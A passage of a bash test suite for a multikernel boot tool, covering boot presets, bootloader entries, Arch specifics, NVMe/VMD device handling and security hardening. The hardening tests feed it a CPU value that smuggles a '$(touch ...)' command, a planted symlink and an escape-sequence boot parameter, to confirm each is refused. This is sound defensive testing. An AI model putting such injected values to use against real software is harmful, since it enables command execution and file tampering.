    ls "${DET_BLS_DIR}" | tr '\n' ' ' | sed 's/^/BLS=/'; echo
    grep -qx "options root=UUID=1 rw iommu=pt movablecore=16G mkultra.autolaunch=agent mkultra.preset=gpu@$(mk_preset_stamp gpu)" "${DET_BLS_DIR}/mkultra-preset-gpu.conf" && echo BLS_PRESET_OPTIONS
    # the entry's stamp pins the preset version: a changed preset is not used
    st="$(mk_preset_stamp gpu)"
    mk_cmdline_resources "mkultra.preset=gpu@${st}"; [ "${MK_SEL_CPUS}" = 6-7 ] && echo STAMP_MATCH_USED
    mk_preset_save gpu 8-9 8G >/dev/null 2>&1
    mk_cmdline_resources "mkultra.preset=gpu@${st}"; [ -z "${MK_SEL_CPUS}" ] && grep -q 'changed after the boot menu' <<< "${MK_SEL_PROBLEMS}" && echo STAMP_CHANGED_REFUSED
    mk_preset_save gpu 6-7 8G "0000:01:00.0 0000:01:00.1" >/dev/null 2>&1
    mk_preset_delete gpu >/dev/null 2>&1
    MK_BOOT_VMLINUZ=""; mk_boot_env_write >/dev/null 2>&1; MK_BOOT_VMLINUZ="${P}/esp/vmlinuz-9.9"; MK_BOOT_INITRD="${P}/esp/initramfs-9.9.img"
    _sdboot_write >/dev/null 2>&1
    [ ! -f "${DET_BLS_DIR}/mkultra-preset-gpu.conf" ] && [ -f "${DET_BLS_DIR}/mkultra-preset-big.conf" ] && echo BLS_STALE_REMOVED
    BOOT_DEFAULT_ENTRY=preset:big; echo "DEFAULT=$(_boot_default_id)"
    BOOT_DEFAULT_ENTRY=preset:gone; echo "DEFAULT_GONE=$(_boot_default_id 2>/dev/null)"
    # a broken preset is left out, the menu is still written
    printf 'CHILD_CPUS="0-3"\nCHILD_MEMORY="4G"\n' > "${MK_PRESET_DIR}/broken.conf"
    mk_boot_env_write >/dev/null 2>&1 && ( . "${MK_BOOT_ENV}"; echo "AFTER_BROKEN=${MK_BOOT_PRESET_COUNT}" )
    # a preset left out of the menu is never made the default
    BOOT_DEFAULT_ENTRY=preset:broken; echo "DEFAULT_BROKEN=$(_boot_default_id 2>/dev/null)"
    rm -f "${MK_PRESET_DIR}/broken.conf"
    # a preset is loaded and stamped from ONE copy (a replaced file cannot mix revisions)
    sn="$(mk_preset_snapshot big)"; printf 'CHILD_CPUS="4-5"\nCHILD_MEMORY="2G"\n' > "${sn}"
    mk_preset_load big "${sn}" >/dev/null 2>&1 && echo "SNAPLOAD=${PRESET_CPUS}|${PRESET_MEMORY}|$( [ "$(mk_preset_stamp big "${sn}")" = "$(cksum < "${sn}" | cut -d' ' -f1)" ] && echo same)"
    rm -f "${sn}"
    # the boot integrity baseline follows our own writes only when it matched before
    mkdir -p "${P}/root/detection"; : > "${MK_STATE}/boot-baseline.sha256"; echo x > "${MK_STATE}/boot-baseline.sha256"
    printf '#!/bin/sh\necho "$*" >> %s/integ.calls\n[ "$1" = --verify ] && exit "${INTEG_RC:-0}"\nexit 0\n' "${P}" > "${P}/root/detection/monitor-boot-integrity.sh"; chmod 755 "${P}/root/detection/monitor-boot-integrity.sh"
    DET_BOOTLOADER=systemd-boot; MK_BOOT_VMLINUZ=""
    ( MK_ROOT="${P}/root"; mk_kernel_image() { echo "${P}/esp/vmlinuz-9.9"; }; mk_kernel_initrd() { echo "${P}/esp/initramfs-9.9.img"; }; INTEG_RC=0; export INTEG_RC; mk_boot_entries_write ) >/dev/null 2>&1 && echo "INTEG_CLEAN=$(tr '\n' '~' < "${P}/integ.calls")"
    : > "${P}/integ.calls"
    ( MK_ROOT="${P}/root"; mk_kernel_image() { echo "${P}/esp/vmlinuz-9.9"; }; mk_kernel_initrd() { echo "${P}/esp/initramfs-9.9.img"; }; INTEG_RC=1; export INTEG_RC; mk_boot_entries_write ) > "${P}/integ.out" 2>&1 && echo "INTEG_DRIFT=$(tr '\n' '~' < "${P}/integ.calls")"
    grep -q 'already differed from the integrity baseline' "${P}/integ.out" && echo INTEG_DRIFT_SAID
    rm -f "${MK_STATE}/boot-baseline.sha256"
    [ -f "${DET_BLS_DIR}/mkultra-pick.conf" ] && grep -qx 'options root=UUID=1 rw iommu=pt movablecore=16G mkultra.autolaunch=pick' "${DET_BLS_DIR}/mkultra-pick.conf" && echo BLS_PICK
    grep -q "^menuentry 'PROJ-MK-ULTRA - choose at boot' --class gnu-linux --id 'mkultra-pick'" "${P}/grub.out" && echo GRUB_PICK
) > "${W}/presets.out" 2>&1
grep -qx 'SNAPLOAD=4-5|2G|same' "${W}/presets.out" && ok "presets: loaded and stamped from one copy" || bad "preset snapshot" "$(grep SNAP "${W}/presets.out")"
grep -qx 'INTEG_CLEAN=--verify --quiet~--baseline --quiet --reason boot-entries~' "${W}/presets.out" && ok "boot menu refresh: a clean baseline follows our own write" || bad "integrity clean" "$(grep INTEG "${W}/presets.out")"
grep -qx 'INTEG_DRIFT=--verify --quiet~' "${W}/presets.out" && grep -qx INTEG_DRIFT_SAID "${W}/presets.out" && ok "boot menu refresh: earlier drift is not accepted with it" || bad "integrity drift" "$(grep INTEG "${W}/presets.out")"
grep -qx BLS_PICK "${W}/presets.out" && ok "systemd-boot: 'choose at boot' entry" || bad "BLS pick entry"
grep -qx GRUB_PICK "${W}/presets.out" && ok "GRUB: 'choose at boot' entry" || bad "GRUB pick entry"
for m in CPUS_OK CPU0_REFUSED OFFLINE_REFUSED CPUS_SYNTAX_REFUSED MEM_OK MEM_SMALL_REFUSED MEM_SYNTAX_REFUSED DEVS_OK DEVS_DOTDOT_REFUSED \
         BAD_NAME_REFUSED SAVE_CPU0_REFUSED EVIL_REFUSED EVIL_NOT_RUN BACKTICK_REFUSED ENV_WRITTEN GRUB_SCRIPT_RAN GRUB_PRESET_TITLE \
         GRUB_PRESET_OWN_MOVABLECORE GRUB_PRESET_GLOBAL_MOVABLECORE GRUB_AGENT_KEPT BLS_PRESET_OPTIONS BLS_STALE_REMOVED \
         BACKWARDS_REFUSED HUGE_RANGE_REFUSED_FAST LONG_NUMBER_REFUSED POOLED_CPUS_KNOWN STAMP_MATCH_USED STAMP_CHANGED_REFUSED; do
    grep -qx "${m}" "${W}/presets.out" && ok "presets: ${m}" || bad "presets: ${m}" "$(tr '\n' '~' < "${W}/presets.out" | tail -c 600)"
done
pv() { grep "^$1=" "${W}/presets.out" | head -1 | cut -d= -f2-; }
eq "preset names sorted"             "$(pv NAMES)" "big gpu small "
eq "preset round trip"               "$(pv BIG)" "4-11|24G|0|32G|GPU work"
eq "empty device list = no devices"  "$(pv SMALL)" "1|"
eq "cmdline: preset"                 "$(pv CL1)" "4-11|24G|0|preset big|"
eq "cmdline: memory= beats preset"   "$(pv CL2)" "6-7|12G|1|0000:01:00.0 0000:01:00.1"
eq "cmdline: cpus/memory/devices"    "$(pv CL3)" "8-9|6G|01:00.0 0000:01:00.1"
eq "cmdline: saved device accepted"  "$(pv CL_SAVED)" "1|03:00.0"
eq "cmdline: unsaved device refused" "$(pv CL_UNSAVED)" "0|1"
eq "cmdline: devices=none"           "$(pv CL4)" "1||"
eq "cmdline: bad values ignored"     "$(pv CL5)" "||3"
eq "cmdline: nothing chosen"         "$(pv CL6)" "|"
eq "boot.env preset count"           "$(pv ENVCOUNT)" "3"
eq "boot.env first preset"           "$(pv ENV1 | sed 's/@[0-9]*$/@N/')" "big|root=UUID=1 rw iommu=pt movablecore=32G mkultra.autolaunch=agent mkultra.preset=big@N"
eq "GRUB: host + agent + choose at boot + 3 presets"  "$(pv MENUENTRIES)" "6"
eq "BLS entries"                     "$(pv BLS)" "mkultra-agent.conf mkultra-host.conf mkultra-pick.conf mkultra-preset-big.conf mkultra-preset-gpu.conf mkultra-preset-small.conf "
eq "default entry preset:NAME"       "$(pv DEFAULT)" "mkultra-preset-big"
eq "default to a missing preset"     "$(pv DEFAULT_GONE)" ""
eq "broken preset left out"          "$(pv AFTER_BROKEN)" "2"
eq "skipped preset not the default"  "$(pv DEFAULT_BROKEN)" ""
for k in $(grep -o '^[A-Z_]*=' "${ROOT}/etc/mkultra.conf.example"); do grep -q "^| \`${k%=}\` |" "${ROOT}/docs/SETTINGS.md" || echo "${k%=}"; done > "${W}/undoc"
eq "every setting is in SETTINGS.md" "$(cat "${W}/undoc")" ""
( cd "${ROOT}"; python3 - README.md docs/*.md <<'PY'
import os, re, sys
def anchors(f): return {re.sub(r"[^\w\- ]", "", h.lower()).replace(" ", "-") for h in re.findall(r"^#+ (.+)$", open(f).read(), re.M)}
bad = [f"{f}: {l}" for f in sys.argv[1:] for l in re.findall(r"\]\((?!http)([^)]+)\)", open(f).read())
       for p, _, a in [l.partition("#")] for t in [os.path.normpath(os.path.join(os.path.dirname(f), p)) if p else f]
       if not os.path.exists(t) or (a and (os.path.isdir(t) or a not in anchors(t)))]
print("\n".join(bad))
PY
) > "${W}/links" || echo "the check itself failed" >> "${W}/links"; eq "links in the documents lead somewhere" "$(cat "${W}/links")" ""
grep -q 'mkultra.preset' "${ROOT}/docs/GUIDE.md" && ok "boot-time choice documented" || bad "boot-time choice documented"
grep -q 'preset save NAME' <<< "$("${ROOT}/bin/mkultra" help)" && ok "help lists preset save" || bad "help lists preset save"

echo "== Arch specifics =="
(
    set +e
    A="${W}/arch"; mkdir -p "${A}/esp/loader" "${A}/boot" "${A}/bin" "${A}/etc" "${A}/state"
    # shellcheck disable=SC1091
    MK_ROOT="${ROOT}"; . "${ROOT}/lib/common.sh"; . "${ROOT}/lib/detect.sh"; . "${ROOT}/lib/backend.sh"; . "${ROOT}/lib/bootloader.sh"
    MK_MANIFEST="${A}/state/manifest"; MK_BACKUP_DIR="${A}/state/backup"
    echo k > "${A}/esp/vmlinuz-9.9"; echo i > "${A}/esp/initramfs-9.9.img"
    DET_BLS_DIR="${A}/esp/loader/entries"; BOOT_DEFAULT_ENTRY=unchanged
    MK_BOOT_VMLINUZ="${A}/esp/vmlinuz-9.9"; MK_BOOT_INITRD="${A}/esp/initramfs-9.9.img"; MK_BOOT_UCODE=""; MK_BOOT_KVER=9.9
    MK_BOOT_CMDLINE_HOST="root=UUID=x rw"; MK_BOOT_CMDLINE_AGENT="root=UUID=x rw mkultra.autolaunch=agent"
    _sdboot_write >/dev/null 2>&1
    [ -f "${DET_BLS_DIR}/mkultra-agent.conf" ] && echo ENTRIES_CREATED
    grep -qx 'linux   /vmlinuz-9.9' "${DET_BLS_DIR}/mkultra-host.conf" 2>/dev/null && echo KERNEL_ON_ESP_NOT_COPIED
    [ ! -d "${A}/esp/mkultra" ] && echo NO_DUPLICATE
    DET_BLS_DIR="${A}/nowhere/loader/entries"; _sdboot_write >/dev/null 2>&1 || echo NO_LOADER_REFUSED
    # busybox choice: a reduced build is passed over for a complete one
    printf '#!/bin/sh\n[ "$1" = --list ] && printf "sh\\nmount\\ncat\\n"\n' > "${A}/bin/busybox-small"
    printf '#!/bin/sh\n[ "$1" = --list ] && printf "%%s\\n" %s\n' "${MK_BUSYBOX_APPLETS} blkid" > "${A}/bin/busybox-full"
    chmod +x "${A}/bin/"*
    [ -n "$(_mk_busybox_missing "${A}/bin/busybox-small")" ] && echo SMALL_DETECTED
    [ -z "$(_mk_busybox_missing "${A}/bin/busybox-full")" ] && echo FULL_ACCEPTED
    mk_cmdline_strip 'initrd=\intel-ucode.img initrd=\initramfs-linux.img root=PARTUUID=ab-cd zswap.enabled=0 rw rootfstype=ext4'
) > "${W}/arch.out" 2>&1
for m in ENTRIES_CREATED KERNEL_ON_ESP_NOT_COPIED NO_DUPLICATE NO_LOADER_REFUSED SMALL_DETECTED FULL_ACCEPTED; do
    grep -qx "${m}" "${W}/arch.out" && ok "arch: ${m}" || bad "arch: ${m}" "$(cat "${W}/arch.out")"
done
grep -qx 'root=PARTUUID=ab-cd zswap.enabled=0 rw rootfstype=ext4' "${W}/arch.out" && ok "arch: systemd-boot initrd= arguments dropped from the inherited command line" || bad "arch cmdline" "$(tail -1 "${W}/arch.out")"
grep -q 'KERNEL=="mktty\*", TAG+="systemd"' "${ROOT}/pre-install/install-child-kernel.sh" && ok "child gets a device unit for its console (login prompt)" || bad "mktty udev rule" ""
grep -q 'pacstrap -c -G ' "${ROOT}/pre-install/install-child-kernel.sh" && ok "host pacman keyring is not copied into the child" || bad "pacstrap -G" ""
grep -q 'mkinitcpio -k "${kver}" -g "${img}" || irc=' "${ROOT}/pre-install/build-multikernel.sh" && ok "a mkinitcpio warning exit does not abort the kernel install" || bad "mkinitcpio tolerance" ""

echo "== Kernel build: disk space check =="
if [ "$(id -u)" = 0 ]; then
    D="${W}/dfshim"; mkdir -p "${D}"
    cat > "${D}/df" <<'EOF'
#!/bin/bash
p="${@: -1}"
case "$p" in /boot*) mp=/boot; free=${FAKE_BOOT_FREE:-400} ;; *) mp=/; free=${FAKE_ROOT_FREE:-50000} ;; esac
echo "Filesystem 1M-blocks Used Available Capacity Mounted on"
if [[ "$*" == *-x* ]]; then echo "/dev/h 900000 1 800000 1% /home"; exit 0; fi
echo "/dev/x 100000 1 $free 1% $mp"
EOF
    chmod +x "${D}/df"
    sp() { env PATH="${D}:${PATH}" "$@" bash "${ROOT}/pre-install/build-multikernel.sh" --dry-run --src /opt/none/linux --base "${SPB}" 2>&1; }
    SPB=running;       out=$(sp env FAKE_ROOT_FREE=14000 FAKE_BOOT_FREE=400)
    grep -q "enough for a 'running' build" <<< "${out}" && ok "14 GB free is enough for a full-config build" || bad "space: full fits" "${out}"
    SPB=running;       out=$(sp env FAKE_ROOT_FREE=8000 FAKE_BOOT_FREE=400)
    grep -q "configure (base: running-local)" <<< "${out}" && ok "full config that does not fit falls back to running-local" || bad "space: fallback" "${out}"
    SPB=running-local; out=$(sp env FAKE_ROOT_FREE=6000 FAKE_BOOT_FREE=120)
    grep -q "enough for a 'running-local' build" <<< "${out}" && ok "6 GB + 120 MiB /boot is enough for running-local" || bad "space: local fits" "${out}"
    SPB=running-local; out=$(sp env FAKE_ROOT_FREE=3000 FAKE_BOOT_FREE=40)
    grep -q '/boot: 40 MiB free' <<< "${out}" && grep -q '/: 3000 MiB free' <<< "${out}" && grep -q '/home' <<< "${out}" \
        && ok "a real shortage names each filesystem, its figures and where the build tree would fit" || bad "space: shortage report" "${out}"
    SPB=running-local; out=$(sp env FAKE_ROOT_FREE=3000 FAKE_BOOT_FREE=40 MK_SPACE_CHECK=off)
    grep -q 'check is switched off' <<< "${out}" && ok "MK_SPACE_CHECK=off continues" || bad "space: override" "${out}"
else
    echo "  skip (needs root)"
fi

echo "== kerf / kernel match (message channel) =="
(
    set +e
    K="${W}/ring"; mkdir -p "${K}/sys/instances/new-ok" "${K}/sys/instances/new-bad" "${K}/sys/instances/old" "${K}/p1/venv/lib/kerf/dtc" "${K}/p2/venv/lib/kerf/dtc"
    MK_ROOT="${ROOT}"; . "${ROOT}/lib/common.sh"; . "${ROOT}/lib/backend.sh"
    MK_SYSFS="${K}/sys"
    printf 'xx\0chosen\0multikernel,ipi-buffer\0cpus\0' > "${K}/sys/instances/new-ok/device_tree"
    printf 'xx\0chosen\0cpus\0memory\0'                 > "${K}/sys/instances/new-bad/device_tree"
    printf 'xx\0cpus\0memory\0'                         > "${K}/sys/instances/old/device_tree"
    mk_instance_has_ring new-ok  && echo RING_SEEN
    mk_instance_has_ring new-bad || echo NO_RING_DETECTED
    mk_instance_has_ring old     && echo OLD_KERNEL_NOT_FLAGGED
    mk_instance_has_ring absent  && echo UNKNOWN_NOT_FLAGGED
    echo 'fdt_sw.property("multikernel,ipi-buffer", b"")' > "${K}/p1/venv/lib/kerf/dtc/overlay.py"
    echo 'fdt_sw.property("memory", b"")'                 > "${K}/p2/venv/lib/kerf/dtc/overlay.py"
    MK_PREFIX="${K}/p1"; mk_kerf_requests_ring && echo NEW_KERF_OK
    MK_PREFIX="${K}/p2"; mk_kerf_requests_ring || echo OLD_KERF_DETECTED
) > "${W}/ring.out" 2>&1
for m in RING_SEEN NO_RING_DETECTED OLD_KERNEL_NOT_FLAGGED UNKNOWN_NOT_FLAGGED NEW_KERF_OK OLD_KERF_DETECTED; do
    grep -qx "${m}" "${W}/ring.out" && ok "ring: ${m}" || bad "ring: ${m}" "$(cat "${W}/ring.out")"
done
grep -q 'kerf_from_source' "${ROOT}/install" && ! grep -q 'installing kerf${ver:+ ${ver}} from PyPI' "${ROOT}/install" && ok "latest track installs kerf from its repository, not the lagging release" || bad "kerf source" ""
[ "$(printf 'z0at\n' | tr -c 'A-Za-z0-9._\n-' '_')" = z0at ] && grep -q "tr -c 'A-Za-z0-9._\\\\n-'" "${ROOT}/bin/mkultra" && ok "report file name keeps the host name" || bad "report hostname" ""

echo "== console capture writes through immediately =="
CT="${W}/cap"; mkdir -p "${CT}"; mkfifo "${CT}/f"
( exec 9>"${CT}/f"; printf 'boot line\n' >&9; sleep 1; printf 'MKULTRA-SMOKE-OK\n' >&9; sleep 5 ) &
( dd bs=65536 iflag=count_bytes count=1048576 status=none < "${CT}/f" >> "${CT}/log" ) &
sleep 4
grep -q MKULTRA-SMOKE-OK "${CT}/log" 2>/dev/null && ok "console output reaches the log while the child is still running" || bad "capture is buffered" "$(wc -c < "${CT}/log" 2>/dev/null) bytes"
wait
grep -q 'exec head -c' "${ROOT}/lib/backend.sh" && bad "console capture still uses buffered head" "" || ok "console capture does not use a buffered reader"
grep -q 'mknod -m 600 "${root}/dev/console" c 5 1' "${ROOT}/lib/backend.sh" && ok "initramfs carries /dev/console for init" || bad "initramfs console node" ""

echo "== NVMe behind Intel VMD (PCI domain 10000) =="
(
    set +e
    MK_ROOT="${ROOT}"; . "${ROOT}/lib/common.sh"; . "${ROOT}/lib/detect.sh"; . "${ROOT}/lib/backend.sh"
    # the laptop from the field report: both NVMe drives and the VMD controller in IOMMU group 6
    readlink() {
        case "${*: -1}" in
            /sys/class/block/nvme0n1/device) echo /sys/devices/pci0000:00/0000:00:0e.0/pci10000:e0/10000:e0:1b.0/10000:e1:00.0/nvme/nvme0 ;;
            /sys/class/block/nvme1n1/device) echo /sys/devices/pci0000:00/0000:00:0e.0/pci10000:e0/10000:e0:1d.0/10000:e2:00.0/nvme/nvme1 ;;
            /sys/bus/pci/devices/0000:00:0e.0/iommu_group|/sys/bus/pci/devices/10000:e[0-2]:*/iommu_group) echo /sys/kernel/iommu_groups/6 ;;
            /sys/bus/pci/devices/0000:01:00.0/iommu_group) echo /sys/kernel/iommu_groups/14 ;;
            /sys/bus/pci/devices/0000:6d:00.0/iommu_group) echo /sys/kernel/iommu_groups/23 ;;
            /sys/bus/pci/devices/0000:00:14.0/iommu_group) echo /sys/kernel/iommu_groups/7 ;;
            *) return 1 ;;
        esac
    }
    mk_host_disks() { echo nvme0n1; }; mk_root_disks() { echo nvme0n1; }
    [ "$(readlink -f /sys/class/block/nvme0n1/device | grep -oE "${MK_PCI_RE}" | tail -1)" = 10000:e1:00.0 ] && [ "$(mk_pci_path_of_dev nvme0n1)" = "0000:00:0e.0 10000:e0:1b.0 10000:e1:00.0" ] && echo DOMAIN_OK
    mk_is_pci 10000:e1:00.0 && mk_is_pci 0000:01:00.0 && ! mk_is_pci nvme0n1 && echo ISPCI_OK
    mk_pci_carries_disk 10000:e1:00.0 nvme0n1 && echo CTRL_CARRIES
    mk_pci_carries_disk 0000:00:0e.0 nvme0n1 && echo VMD_CARRIES
    mk_pci_carries_disk 10000:e2:00.0 nvme0n1 && echo GROUP_PEER_CARRIES
    mk_pci_carries_disk 0000:01:00.0 nvme0n1 || echo GPU_FREE
    out="$(mk_devices_sanitize "0000:00:02.0 0000:01:00.0 0000:00:0e.0 10000:e1:00.0 10000:e2:00.0 10000:e0:1b.0" 2>/dev/null)"
    [ "${out}" = "0000:00:02.0 0000:01:00.0" ] && echo SANITIZED || echo "SANITIZE_GOT: ${out}"
    DET_NICS="0000:6d:00.0|iwlwifi|23|default-network|wifi"; DET_USB_CONTROLLERS="0000:00:14.0|xhci_hcd|7|keyboard|usb"; DET_GPUS="0000:01:00.0|nouveau|14||gpu"
    mk_devices_lockout "0000:6d:00.0 0000:00:14.0" >/dev/null && echo LOCKOUT_SEEN
    mk_devices_lockout "0000:01:00.0 0000:00:14.0" >/dev/null || echo KEYBOARD_ALONE_OK
    mk_devices_lockout "0000:01:00.0 0000:6d:00.0" >/dev/null || echo NETWORK_ALONE_OK
    ( mk_device_preflight "10000:e1:00.0" ) >/dev/null 2>&1 || echo PREFLIGHT_REFUSES_ROOT_NVME
    ( mk_device_preflight "0000:00:0e.0" ) >/dev/null 2>&1 || echo PREFLIGHT_REFUSES_VMD
    ( mk_device_preflight "0000:6d:00.0 0000:00:14.0" ) >/dev/null 2>&1 || echo PREFLIGHT_REFUSES_LOCKOUT
) > "${W}/vmd.out" 2>&1
for m in DOMAIN_OK ISPCI_OK CTRL_CARRIES VMD_CARRIES GROUP_PEER_CARRIES GPU_FREE SANITIZED LOCKOUT_SEEN KEYBOARD_ALONE_OK NETWORK_ALONE_OK PREFLIGHT_REFUSES_ROOT_NVME PREFLIGHT_REFUSES_VMD PREFLIGHT_REFUSES_LOCKOUT; do
    grep -qx "${m}" "${W}/vmd.out" && ok "vmd: ${m}" || bad "vmd: ${m}" "$(cat "${W}/vmd.out")"
done

echo "== NVIDIA driver for the child / tied disks =="
I="${ROOT}/pre-install/install-child-kernel.sh"
grep -q 'pacman -Swdd --noconfirm nvidia-open-dkms' "${I}" && ! grep -qE 'pacman -S(yu)? [^w]*nvidia-open-dkms|pacstrap[^\n]*nvidia-open-dkms' "${I}" \
    && ok "NVIDIA module source is only downloaded, never installed on the host or via DKMS" || bad "nvidia source handling" ""
grep -q 'updates/nvidia' "${I}" && ! grep -q 'modprobe nvidia\|insmod' "${I}" && ok "NVIDIA modules go into the child's module directory and are never loaded here" || bad "nvidia install target" ""
grep -q 'build_nvidia_arch || mk_warn' "${I}" && ok "a failed NVIDIA build does not abort the child build" || bad "nvidia failure handling" ""
grep -q '\[ "${RAM}" = 1 \] && \[ -z "$(child_pci_devices)" \]' "${I}" && ok "an in-memory child that is given devices keeps its drivers" || bad "ram trim with devices" ""
( MK_ROOT="${ROOT}"; . "${ROOT}/lib/common.sh"; mk_load_config 2>/dev/null; [ "${CHILD_NVIDIA}" = auto ] ) && ok "CHILD_NVIDIA defaults to auto" || bad "CHILD_NVIDIA default" ""
grep -q 'REC_CHILD_DISK_TIED' "${ROOT}/install" && grep -q 'REC_CHILD_DISK_TIED' "${ROOT}/lib/detect.sh" && ok "disks tied to the host's controller are not offered as child disks" || bad "tied disks" ""

echo "== USB/SD child boot, security & feature conflict fixes =="
mods_out="$(CHILD_ROOT_FS=btrfs CHILD_DISK="" mk_child_root_modules)"
case " ${mods_out} " in
    *" crc32c_generic "*" btrfs "*) ok "crypto softdeps precede root filesystem module" ;;
    *) bad "crypto softdep order" "${mods_out}" ;;
esac
case " ${mods_out} " in
    *" rtsx_pci_sdmmc "*" rtsx_usb_sdmmc "*) ok "Realtek SD card reader modules included" ;;
    *) bad "Realtek SD modules" "${mods_out}" ;;
esac
grep -qw blkid <<< "${MK_BUSYBOX_APPLETS}" && ok "busybox applet check requires blkid" || bad "blkid applet check" "${MK_BUSYBOX_APPLETS}"
grep -q 'UUID=\*|LABEL=\*|PARTUUID=\*' "${ROOT}/lib/backend.sh" && ok "minimal child initrd handles PARTUUID=" || bad "child initrd PARTUUID" ""
grep -q 'exec </dev/console >/dev/console 2>&1' "${ROOT}/lib/backend.sh" && ok "minimal child initrd redirects /dev/console" || bad "child initrd console redirect" ""
grep -q 'MISC_RTSX_PCI' "${ROOT}/config/child-drivers.list" && grep -q 'CRYPTO_CRC32C' "${ROOT}/config/child-drivers.list" && ok "child-drivers.list includes SD reader and crypto drivers" || bad "child-drivers.list" ""
grep -q '0x0805\*' "${ROOT}/lib/detect.sh" && grep -q 'rtsx_pci' "${ROOT}/lib/detect.sh" && ok "PCI scanner detects SD host controllers and Realtek readers" || bad "PCI SD detection" ""
grep -q 'mk_conf_trusted "${ANSWERS}"' "${ROOT}/install" && ok "installer validates --answers file ownership/mode" || bad "answers trust check" ""
grep -q 'chmod 0700 "${SRC}/certs"' "${ROOT}/pre-install/build-multikernel.sh" && grep -q '^check_toolchain$' "${ROOT}/pre-install/build-multikernel.sh" && ok "kernel build checks toolchain and protects certs/ before make" || bad "build-multikernel hardening" ""
grep -qF 'find "${MK_PREFIX}" ! -type l -exec chmod go-w {} +' "${ROOT}/install" && ok "install_tree fixes go-w on venv/kerf-src for mk_tree_trusted" || bad "venv permissions" ""
grep -q 'add|remove' "${ROOT}/lib/bootloader.sh" && ok "kernel-install hook gated on add|remove" || bad "kernel-install hook" ""
grep -q -- '--sparse' "${ROOT}/response/preserve-data.sh" && ok "preserve-data uses tar --sparse" || bad "preserve-data sparse" ""
grep -q 'start --help' "${ROOT}/lib/backend.sh" && grep -q -- '--attach' "${ROOT}/lib/backend.sh" && grep -q 'start "${flag}" "${name}"' "${ROOT}/lib/backend.sh" && ok "mk_instance_start prefers kerf start --attach (0.6.0+) and falls back to --console / kerf console" || bad "kerf start attach/console fallback" ""
( MK_STATE="${W}/nodet"; REC_CHILD_DISK_TIED=""; mk_detect_report >/dev/null ) && ( MK_STATE="${W}/nodet"; REC_CHILD_DISK_TIED="nvme1n1"; mk_detect_report | grep -q 'Not usable.*nvme1n1' ) \
    && ok "mk_detect_report renders cleanly with and without tied disks" || bad "mk_detect_report heredoc" ""

echo "== audit hardening (sizes, boot parameters, report file, watcher, TUI presets) =="
eq "size: leading zero is decimal" "$(mk_size_bytes 08G)" "8589934592"
mk_size_bytes 99999999999999999999G >/dev/null && bad "size: overflow refused" || ok "size: overflow refused"
mk_size_bytes 1048577G >/dev/null && bad "size: above 1 PiB refused" || ok "size: above 1 PiB refused"
eq "size: 1 PiB accepted" "$(mk_size_bytes 1024T)" "1125899906842624"
(
    . "${ROOT}/lib/presets.sh"
    w="$(mk_memory_valid 9999999999999999999G)"; [[ "${w}" == *"too large"* ]] && echo MEM_HUGE || echo "MEM_HUGE_BAD ${w}"
    mk_device_list_valid "/dev/*" >/dev/null 2>&1 && echo GLOB_ACCEPTED || echo GLOB_REFUSED
    MK_PRESET_DIR="${W}/nopresets"; CHILD_DEVICES="0000:01:00.0"; CHILD_DISK=""
    mk_cmdline_resources "mkultra.devices=/dev/* quiet"
    echo "CLG=${MK_SEL_DEVICES_SET}|${MK_SEL_PROBLEMS:0:23}"
    mk_cmdline_resources $'mkultra.memory=8G\e[2J quiet'
    [[ "${MK_SEL_PROBLEMS}" == *$'\e'* ]] && echo CTRL_KEPT || echo CTRL_STRIPPED
) > "${W}/hard.out" 2>&1
grep -qx MEM_HUGE "${W}/hard.out" && ok "memory: a huge size says too large" || bad "huge memory" "$(cat "${W}/hard.out")"
grep -qx GLOB_REFUSED "${W}/hard.out" && ok "device list: a pattern is refused, not expanded" || bad "device glob" "$(cat "${W}/hard.out")"
grep -qx 'CLG=0|mkultra.devices ignored' "${W}/hard.out" && ok "boot parameters: mkultra.devices=/dev/* is ignored" || bad "cmdline glob" "$(cat "${W}/hard.out")"
grep -qx CTRL_STRIPPED "${W}/hard.out" && ok "boot parameters: control characters never reach the console" || bad "cmdline control chars" "$(cat "${W}/hard.out")"
( mk_mount_sysfs() { :; }; mk_cpus_physical() { echo 8,10; }; mk_kerf() { return 0; }; MK_RUN="${W}/pool-inj-run"; MK_POOL_ENV="${W}/pool-inj.env"; _mk_pool_apply '4-5$(touch '"${W}"'/pool-ran)' 4G "" ) >/dev/null 2>&1 \
    && bad "pool: odd CPU text refused before the record is written" || { [ ! -e "${W}/pool-inj.env" ] && ok "pool: odd CPU text refused before the record is written" || bad "pool record written"; }
# the report file: never through a link planted at its name
printf 'report' > "${W}/rep.src"; echo secret > "${W}/rep.target"; ln -s "${W}/rep.target" "${W}/rep.out"
mk_deliver_file "${W}/rep.src" "" "${W}/rep.out" && bad "report: a link at the destination is refused" || { [ "$(cat "${W}/rep.target")" = secret ] && ok "report: a link at the destination is refused" || bad "report followed the link"; }
mk_deliver_file "${W}/rep.src" "" "${W}/rep.new" && [ "$(cat "${W}/rep.new")" = report ] && [ "$(stat -c %a "${W}/rep.new")" = 600 ] && ok "report: written private (0600)" || bad "report delivery" "$(ls -l "${W}"/rep.* 2>&1)"
if [ "$(id -u)" = 0 ] && id nobody >/dev/null 2>&1 && command -v runuser >/dev/null; then
    mkdir -p "${W}/roothome"; chmod 755 "${W}/roothome"
    mk_deliver_file "${W}/rep.src" nobody "${W}/roothome/r.tgz" && bad "report: written as the user, not as root" || { [ ! -e "${W}/roothome/r.tgz" ] && ok "report: written as the user, not as root" || bad "report written as root"; }
fi
grep -q 'mk_deliver_file "${tarball}" "${owner}"' "${ROOT}/bin/mkultra" && ! grep -q -- '-czf "${out}"' "${ROOT}/bin/mkultra" && ok "report: the archive is never written by root into the user's home" || bad "report writes as root"
# the watcher and the daily audit refuse a tree that is not root's alone
if [ "$(id -u)" = 0 ]; then
    cp -a "${ROOT}" "${W}/audit-tree"; rm -rf "${W}/audit-tree/.git"; chmod g+w "${W}/audit-tree/lib/common.sh"
    ( unset MK_ROOT MK_COMMON_LOADED; timeout 10 bash "${W}/audit-tree/detection/resident-watch.sh" ) >/dev/null 2>&1
    eq "watcher: refuses a group-writable tree (no restart loop)" "$?" "78"
    ( unset MK_ROOT MK_COMMON_LOADED; timeout 10 bash "${W}/audit-tree/scripts/security-audit.sh" --quiet ) > "${W}/aud.out" 2>&1
    eq "audit: refuses a group-writable tree" "$?" "2"
    rm -rf "${W}/audit-tree"
fi
( MK_LAUNCH_MEMORY=""; mk_launch_validate 04-05 1G ) >/dev/null 2>&1 && ok "a zero-padded saved CPU (04) is CPU 4" || bad "zero-padded CPUs"
: > "${W}/tui.calls"
: > "${W}/has-boot.env"
